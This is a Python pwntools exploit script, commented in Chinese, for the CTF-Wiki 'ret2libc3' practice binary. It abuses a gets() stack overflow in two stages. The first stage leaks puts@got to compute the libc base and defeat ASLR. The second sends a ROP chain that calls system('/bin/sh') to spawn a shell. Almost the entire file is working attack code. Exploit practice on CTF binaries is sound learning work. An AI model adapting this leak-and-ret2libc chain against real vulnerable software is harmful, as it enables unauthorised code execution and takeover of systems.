#!/usr/bin/env python3
"""
ret2libc3 —— 泄漏 GOT 求 libc 基址，再调用 system("/bin/sh")

程序：bamboofox ret2libcGOT / ret2libc3（CTF-Wiki，i386，动态链接）
保护：Partial RELRO / No canary / NX enabled / No PIE，但系统开启 ASLR
漏洞：gets(buf1) 栈溢出；程序既没有 system，也没有 "/bin/sh"

两阶段：
  阶段 1: puts(puts@got) 泄漏 puts 的运行时地址，返回 main 再次触发漏洞
  阶段 2: libc_base = puts_runtime - puts_offset
          system = libc_base + system_offset
          binsh  = libc_base + binsh_offset
          调用 system("/bin/sh")

注意：main 序言里有 `and esp, 0xfffffff0`，第二次进入 main 时栈对齐
可能变化，buf 到返回地址的距离会从 112 变成 104。脚本默认 104，
可用 --off2 覆盖。
"""

from common import *

OFFSET1 = 112
OFFSET2_DEFAULT = 104
LIBC = "/lib32/libc.so.6"


def main():
    parser = build_parser("ret2libc3 exploit")
    parser.add_argument("--off2", type=int, default=OFFSET2_DEFAULT,
                        help="第二次进入 main 时的偏移（默认 104）")
    args = parser.parse_args()
    init()

    elf = ELF(bin_path("ret2libc3"))
    libc = ELF(LIBC, checksec=False)

    puts_plt = elf.plt["puts"]
    puts_got = elf.got["puts"]
    main_addr = elf.symbols["main"]
    puts_off = libc.symbols["puts"]
    system_off = libc.symbols["system"]
    binsh_off = next(libc.search(b"/bin/sh"))

    log.info("puts@plt = %#x, puts@got = %#x, main = %#x", puts_plt, puts_got, main_addr)
    log.info("libc(%s): puts=%#x system=%#x binsh=%#x", LIBC, puts_off, system_off, binsh_off)

    # ---------- 阶段 1：泄漏 puts 的真实地址 ----------
    payload1 = flat(
        b"A" * OFFSET1,
        p32(puts_plt),
        p32(main_addr),   # puts 返回后重新进入 main
        p32(puts_got),    # puts 的参数：打印 GOT 中的 4 字节
    )

    p = process(bin_path("ret2libc3"))
    p.recvuntil(b"!?")
    p.sendline(payload1)

    leak = p.recv(4)
    puts_addr = u32(leak)
    libc_base = puts_addr - puts_off
    system_addr = libc_base + system_off
    binsh_addr = libc_base + binsh_off

    log.info("泄漏 puts = %#x", puts_addr)
    log.info("libc_base = %#x (页对齐: %s)", libc_base, libc_base & 0xFFF == 0)
    log.info("system    = %#x", system_addr)
    log.info("/bin/sh   = %#x", binsh_addr)
    check(libc_base & 0xFFF == 0, "libc 基址页对齐，泄漏计算正确")

    # ---------- 阶段 2：system("/bin/sh") ----------
    payload2 = flat(
        b"A" * args.off2,
        p32(system_addr),
        p32(0xDEADBEEF),
        p32(binsh_addr),
    )
    log.info("阶段 2 偏移 = %d", args.off2)
    p.sendlineafter(b"!?", payload2)
    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
